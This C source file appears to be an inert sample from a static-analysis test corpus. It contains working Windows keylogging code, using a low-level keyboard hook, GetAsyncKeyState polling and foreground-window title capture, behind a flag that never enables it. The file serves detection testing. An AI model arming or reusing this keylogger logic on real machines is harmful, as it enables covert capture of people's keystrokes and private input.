/* MalSight static test corpus - keylogging capability.
 *
 * INERT. The capability code is compiled in for static analysers to find, but
 * `armed` is volatile and always 0, so none of it runs. Expected findings:
 * keystroke logging by polling and by a low-level keyboard hook (T1056.001),
 * foreground-window capture.
 */
#include <windows.h>
#include <stdio.h>

static volatile int armed = 0;
static HHOOK hook;

static LRESULT CALLBACK on_key(int code, WPARAM wparam, LPARAM lparam)
{
    if (code == HC_ACTION && wparam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT *key = (KBDLLHOOKSTRUCT *)lparam;
        printf("hook %lu\n", key->vkCode);
    }
    return CallNextHookEx(hook, code, wparam, lparam);
}

static void poll_keys(void)
{
    char title[256];
    for (int round = 0; round < 1000; round++) {
        HWND window = GetForegroundWindow();
        GetWindowTextA(window, title, sizeof title);
        for (int vk = 8; vk < 256; vk++) {
            if (GetAsyncKeyState(vk) & 1)
                printf("%s:%d\n", title, vk);
        }
        Sleep(10);
    }
}

int main(void)
{
    if (armed == 0x4D53) {
        MSG msg;
        hook = SetWindowsHookExA(WH_KEYBOARD_LL, on_key, GetModuleHandleA(NULL), 0);
        poll_keys();
        while (GetMessageA(&msg, NULL, 0, 0)) {
            TranslateMessage(&msg);
            DispatchMessageA(&msg);
        }
    }
    puts("MalSight static test file (keylogging capability). Inert.");
    return 0;
}
